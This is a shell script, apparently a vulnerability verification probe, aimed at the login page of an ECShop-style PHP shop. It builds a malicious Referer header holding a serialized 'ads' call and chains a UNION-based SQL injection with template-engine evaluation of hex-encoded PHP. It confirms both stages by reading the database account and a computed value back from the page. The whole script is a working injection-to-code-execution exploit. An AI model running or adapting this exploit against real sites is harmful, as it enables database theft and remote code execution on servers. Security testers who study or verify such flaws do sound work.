#!/bin/sh
# Verify probe: requests the sign-in page without signing in, with a Referer
# header that carries one serialized "ads" call between two copies of the
# template engine's marker. Prints one line per request.
set -u
url='http://127.0.0.1/user.php?act=login'
mark='45ea207d7a2b68c49582d2d22adf953a'
out=/tmp/vs-referer-probe.html

# The "id" argument ends the quoted position id and opens a UNION; the "num"
# argument, which the query appends after LIMIT, supplies the SELECT. The
# second column repeats the id (0x2d312720554e494f4e2f2a is -1' UNION/*) so
# the row is accepted; the ninth column is the ad position template.
id="-1' UNION/*"
referer() {
  num="*/SELECT 1,0x2d312720554e494f4e2f2a,2,4,5,6,7,8,$1,10-- -"
  printf '%sads|a:2:{s:3:"num";s:%d:"%s";s:2:"id";s:%d:"%s";}%s' \
    "$mark" "${#num}" "$num" "${#id}" "$id" "$mark"
}
fetch() {
  if [ -n "$1" ]; then
    curl -s -m 30 -o "$out" -w '%{http_code}' -H "Referer: $1" "$url"
  else
    curl -s -m 30 -o "$out" -w '%{http_code}' "$url"
  fi
}
back_act() {
  sed -n 's/.*name="back_act" value="\([^"]*\)".*/\1/p' "$out" | head -n 1
}

code=$(fetch '')
if grep -q 'name="act" value="act_login"' "$out"; then r=sign-in-form; else r=no-form; fi
echo "login-page: $code $r"

# Ninth column is the SQL function current_user(): the database account the
# shop connects with comes back as the template text.
code=$(fetch "$(referer 'current_user()')")
case "$(back_act)" in
  ecshop@*) r=database-account-returned ;;
  *) r=nothing-returned ;;
esac
echo "union-select: $code $r"

# Ninth column is the template {$vs'];printf('vsrce-%s-%d', php_sapi_name(), 6007*6011);//}
# (hex encoded). The engine compiles the variable name into PHP source and
# evaluates it, so the page carries the value PHP computed.
tpl=0x7b247673275d3b7072696e7466282776737263652d25732d2564272c207068705f736170695f6e616d6528292c20363030372a36303131293b2f2f7d
code=$(fetch "$(referer "$tpl")")
case "$(back_act)" in
  vsrce-apache2handler-36108077) r=php-evaluated ;;
  *) r=not-evaluated ;;
esac
echo "template-code: $code $r"
rm -f "$out"
